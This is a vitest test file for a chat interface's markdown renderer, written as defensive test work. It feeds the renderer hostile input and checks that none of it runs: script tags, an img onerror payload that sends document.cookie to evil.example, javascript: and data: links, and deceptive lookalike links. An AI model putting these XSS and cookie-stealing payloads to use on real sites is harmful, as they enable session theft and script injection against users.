// The formatter of the chat's answers, with hostile input. It
// lives in the shell (shell/src/parts/markdown.ts and markdown-render.ts) and has no DOM, so it is tested
// here on the elements it makes: no HTML is ever set, raw HTML stays text, links have checked
// addresses and name their host, images are never loaded, and hostile text cannot make it slow.

import { describe, expect, it } from 'vitest';
import { parseMarkdown, safeHref } from '../src/parts/markdown.ts';
import { renderMarkdown } from '../src/parts/markdown-render.ts';

interface Found {
  /** Every element, with its type: a tag name, or a component's name. */
  elements: { type: string; props: Record<string, unknown> }[];
  text: string;
}

/** A React element: what createElement returns (React itself is the shell's, not the hub's). */
interface Element {
  $$typeof: symbol;
  type: unknown;
  props: Record<string, unknown>;
}

function isElement(node: unknown): node is Element {
  return typeof node === 'object' && node !== null && typeof (node as Element).$$typeof === 'symbol' && 'props' in node;
}

/** Walks the elements the formatter made, as React would render them. */
function walk(nodes: unknown): Found {
  const found: Found = { elements: [], text: '' };
  const visit = (node: unknown): void => {
    if (node === null || node === undefined || typeof node === 'boolean') return;
    if (typeof node === 'string' || typeof node === 'number') {
      found.text += String(node);
      return;
    }
    if (Array.isArray(node)) {
      node.forEach(visit);
      return;
    }
    if (!isElement(node)) throw new Error(`not an element: ${JSON.stringify(node)}`);
    const type = typeof node.type === 'string' ? node.type : typeof node.type === 'function' ? node.type.name : 'fragment';
    found.elements.push({ type, props: node.props });
    // A code block is a component; its text is in its props.
    if (type === 'PlainCodeBlock') found.text += String(node.props.text);
    visit(node.props.children);
  };
  visit(nodes);
  return found;
}

const render = (text: string) => walk(renderMarkdown(text));
const types = (found: Found) => found.elements.map((e) => e.type);
const links = (found: Found) => found.elements.filter((e) => e.type === 'a');

/** Nothing the formatter makes may run anything or load anything. */
function expectHarmless(found: Found): void {
  for (const { type, props } of found.elements) {
    expect(['script', 'img', 'iframe', 'object', 'embed', 'style', 'link', 'meta', 'form', 'svg', 'math']).not.toContain(type);
    expect(props).not.toHaveProperty('dangerouslySetInnerHTML');
    for (const [name, value] of Object.entries(props)) {
      expect(name).not.toMatch(/^on/i);
      if (name === 'href') expect(String(value)).toMatch(/^(https?:\/\/|mailto:)/);
      if (name === 'src' || name === 'srcSet' || name === 'action' || name === 'formAction') throw new Error(`${type} has ${name}`);
    }
    if (type === 'a') {
      expect(props).toMatchObject({ target: '_blank', rel: 'noopener noreferrer', referrerPolicy: 'no-referrer' });
    }
  }
}

describe('hostile answers', () => {
  it('shows a script tag as text, and makes no element of it', () => {
    const found = render('Look: <script>alert(document.cookie)</script> done');
    expectHarmless(found);
    expect(found.text).toBe('Look: <script>alert(document.cookie)</script> done');
    expect(types(found)).toEqual(['p', 'fragment']);
  });

  it('shows an image tag with a handler as text', () => {
    const found = render('<img src=x onerror="fetch(\'https://evil.example/\'+document.cookie)">');
    expectHarmless(found);
    // The address in it is a link, with its host beside it.
    expect(found.text).toBe('<img src=x onerror="fetch(\'https://evil.example/evil.example\'+document.cookie)">');
    // The address inside it is just an address: a link that shows where it goes, not an image.
    expect(links(found).map((l) => l.props.href)).toEqual(['https://evil.example/']);
  });

  it('makes no link of javascript:, data: or other addresses, and keeps their words', () => {
    for (const address of ['javascript:alert(1)', 'JaVaScRiPt:alert(1)', 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', 'vbscript:x', 'file:///etc/passwd', '/relative', '//evil.example/x', 'https://user:pass@example.com/']) {
      const found = render(`[click me](${address})`);
      expectHarmless(found);
      expect(links(found)).toEqual([]);
      expect(found.text).toBe('click me');
    }
    // Hidden in an autolink or a bare address, too.
    const auto = render('<javascript:alert(1)> and javascript:alert(2)');
    expect(links(auto)).toEqual([]);
    expect(auto.text).toBe('<javascript:alert(1)> and javascript:alert(2)');
  });

  it('never loads an image: it is a link with its description, naming the host', () => {
    const found = render('![a cat](https://img.example/cat.png "Cat")');
    expectHarmless(found);
    expect(links(found)).toHaveLength(1);
    expect(links(found)[0]?.props).toMatchObject({ href: 'https://img.example/cat.png', title: 'Cat', className: 'md-link md-image' });
    expect(found.text).toBe('Image: a catimg.example');
    // An image with an address that may not be a link: its words only.
    const unsafe = render('![x](javascript:alert(1))');
    expect(links(unsafe)).toEqual([]);
    expect(unsafe.text).toBe('x');
  });

  it('shows where a link goes when its words name another place', () => {
    const found = render('[https://bank.example/login](https://evil.example/login)');
    expectHarmless(found);
    expect(links(found)[0]?.props.href).toBe('https://evil.example/login');
    expect(found.elements.find((e) => e.props.className === 'md-host')).toBeDefined();
    // The words are only text, and the link is the real address.
    expect(found.text).toBe('https://bank.example/login https://evil.example/loginevil.example');
    expect(links(found)[0]?.props.className).toBe('md-link md-real');
    // Every link shows its host, also one whose words are its address.
    expect(render('<https://example.com/a>').text).toBe('https://example.com/aexample.com');
    expect(render('Mail me: mailto:ada@example.com').elements.filter((e) => e.type === 'a')[0]?.props.href).toBe('mailto:ada@example.com');
  });

  it('words that look like an address are no link unless it is that very place', () => {
    /** The address that each link goes to, what it says, and the words beside it. */
    const shown = (text: string) => {
      const found = render(text);
      expectHarmless(found);
      return [found.text, links(found)[0]?.props.href];
    };
    const evil = 'https://evil.example/login';
    expect(shown(`[www.bank.example/login?evil.example](${evil})`)).toEqual([`www.bank.example/login?evil.example ${evil}evil.example`, evil]);
    expect(shown('[paypal.com](https://xn--pypal-4ve.com/)')).toEqual(['paypal.com https://xn--pypal-4ve.com/xn--pypal-4ve.com', 'https://xn--pypal-4ve.com/']);
    expect(shown('[support@bank.example](mailto:x@evil.example)')).toEqual(['support@bank.example x@evil.examplex@evil.example', 'mailto:x@evil.example']);
    // The same place, and words that name none: the words are the link, with its host beside them.
    expect(shown('[bank.example](https://www.bank.example/x)')).toEqual(['bank.examplewww.bank.example', 'https://www.bank.example/x']);
    expect(shown(`[the bank](${evil})`)).toEqual(['the bankevil.example', evil]);
    expect(shown('[write to ada@example.com](mailto:ada@example.com)')).toEqual(['write to ada@example.comada@example.com', 'mailto:ada@example.com']);
  });

  it('decodes entities into text, never into markup', () => {
    const found = render('&lt;b&gt;bold&lt;/b&gt; &amp; &#x3C;script&#x3E;x&#60;/script&#62; &#0; &#xD800; &bogus; &#1114112;');
    expectHarmless(found);
    expect(types(found)).not.toContain('b');
    expect(found.text).toBe('<b>bold</b> & <script>x</script> \ufffd \ufffd &bogus; \ufffd');
  });

  it('copes with nested and unclosed markup', () => {
    expect(render('**bold *both* bold**').elements.map((e) => e.type).filter((t) => ['strong', 'em'].includes(t))).toEqual(['strong', 'em']);
    expect(render('**not closed').text).toBe('**not closed');
    expect(render('`not closed').text).toBe('`not closed');
    expect(render('[not [closed](').text).toBe('[not [closed](');
    expect(render('***both***').elements.map((e) => e.type).filter((t) => ['strong', 'em'].includes(t))).toEqual(['strong', 'em']);
    expect(render('snake_case_name and 2 * 3 * 4').text).toBe('snake_case_name and 2 * 3 * 4');
    // A code block that is still being written runs to the end.
    expect(parseMarkdown('Here:\n```js\nconst a = 1;')).toEqual([
      { kind: 'paragraph', children: [{ kind: 'text', text: 'Here:' }] },
      { kind: 'code', lang: 'js', text: 'const a = 1;', open: true },
    ]);
    // Deep nesting stops at a limit and stays text.
    const deep = render(`${'> '.repeat(40)}deep ${'['.repeat(200)}x${']'.repeat(200)}`);
    expectHarmless(deep);
    expect(deep.text).toContain('deep');
  });

  it('stays fast on a very long line and on piles of markers', () => {
    for (const text of ['a'.repeat(300_000), '*'.repeat(100_000), '_a'.repeat(50_000), '['.repeat(50_000), '`'.repeat(30_000) + 'x', 'https://example.com/' + 'a'.repeat(100_000), '|'.repeat(20_000) + '\n|-|']) {
      const started = performance.now();
      const found = render(text);
      expect(performance.now() - started).toBeLessThan(1500);
      expectHarmless(found);
    }
    expect(render('x'.repeat(300_000)).text).toHaveLength(300_000);
  });

  it('stays fast on many addresses in one run without spaces, and still links a real one', () => {
    for (const text of ['http://a.b/'.repeat(80_000), '/https://a.b'.repeat(70_000), `${'x/http://a.b/'.repeat(50_000)} https://example.com/end`]) {
      const started = performance.now();
      parseMarkdown(text);
      expect(performance.now() - started).toBeLessThan(1500);
    }
    // An address after a run that is too long is still a link, and so is the end of such a run.
    const found = parseMarkdown(`${'http://a.b/'.repeat(1000)} see https://example.com/ok`);
    const links = (found[0] as { children: { kind: string; href?: string }[] }).children.filter((c) => c.kind === 'link').map((c) => c.href);
    expect(links.at(-1)).toBe('https://example.com/ok');
    expect(links[0]?.length).toBeLessThanOrEqual(2048);
    const tail = parseMarkdown(`${'x'.repeat(5000)} ${'y/'.repeat(10)}https://a.example/short`);
    expect(JSON.stringify(tail)).toContain('"href":"https://a.example/short"');
  });
});

describe('what agents write', () => {
  it('formats headings, emphasis, lists, quotes, code, tables and rules as elements', () => {
    const found = render(
      [
        '## Today',
        '',
        'You have **three** things and one _maybe_ ~~cancelled~~ with `code`.',
        '',
        '- Dentist at 10:00',
        '  - bring the card',
        '- [x] Call Bob',
        '- [ ] Book train',
        '',
        '3. third',
        '4. fourth',
        '',
        '> quoted mail',
        '',
        '```ts',
        'const a = "<b>";',
        '```',
        '',
        '| Day | Rain |',
        '|:----|-----:|',
        '| Mon | 10% |',
        '| Tue | 80% |',
        '',
        '---',
        'See https://example.com/x.',
      ].join('\n'),
    );
    expectHarmless(found);
    const kinds = types(found);
    for (const tag of ['h4', 'strong', 'em', 'del', 'code', 'ul', 'li', 'ol', 'blockquote', 'PlainCodeBlock', 'table', 'thead', 'th', 'td', 'hr', 'a']) {
      expect(kinds).toContain(tag);
    }
    expect(found.elements.find((e) => e.type === 'ol')?.props.start).toBe(3);
    expect(found.elements.find((e) => e.type === 'PlainCodeBlock')?.props).toMatchObject({ lang: 'ts', text: 'const a = "<b>";', open: false });
    expect(found.elements.filter((e) => e.type === 'th').map((e) => e.props.style)).toEqual([{ textAlign: 'left' }, { textAlign: 'right' }]);
    expect(found.elements.filter((e) => e.props['aria-label'] === 'done' || e.props['aria-label'] === 'not done').map((e) => e.props['aria-label'])).toEqual(['done', 'not done']);
    // A bare address ends before the full stop.
    expect(links(found).at(-1)?.props.href).toBe('https://example.com/x');
    // Nested list.
    expect(kinds.filter((t) => t === 'ul')).toHaveLength(2);
  });

  it('keeps line breaks inside a paragraph', () => {
    expect(types(render('one\ntwo'))).toContain('br');
  });

  it('accepts only http, https and mailto as link addresses', () => {
    expect(safeHref('https://example.com/a?b#c')).toEqual({ href: 'https://example.com/a?b#c', host: 'example.com' });
    expect(safeHref('mailto:a@example.com')).toEqual({ href: 'mailto:a@example.com', host: '' });
    expect(safeHref('https://exa mple.com')).toBeNull();
    expect(safeHref('ftp://example.com')).toBeNull();
    expect(safeHref('javascript://example.com/%0Aalert(1)')).toBeNull();
  });
});
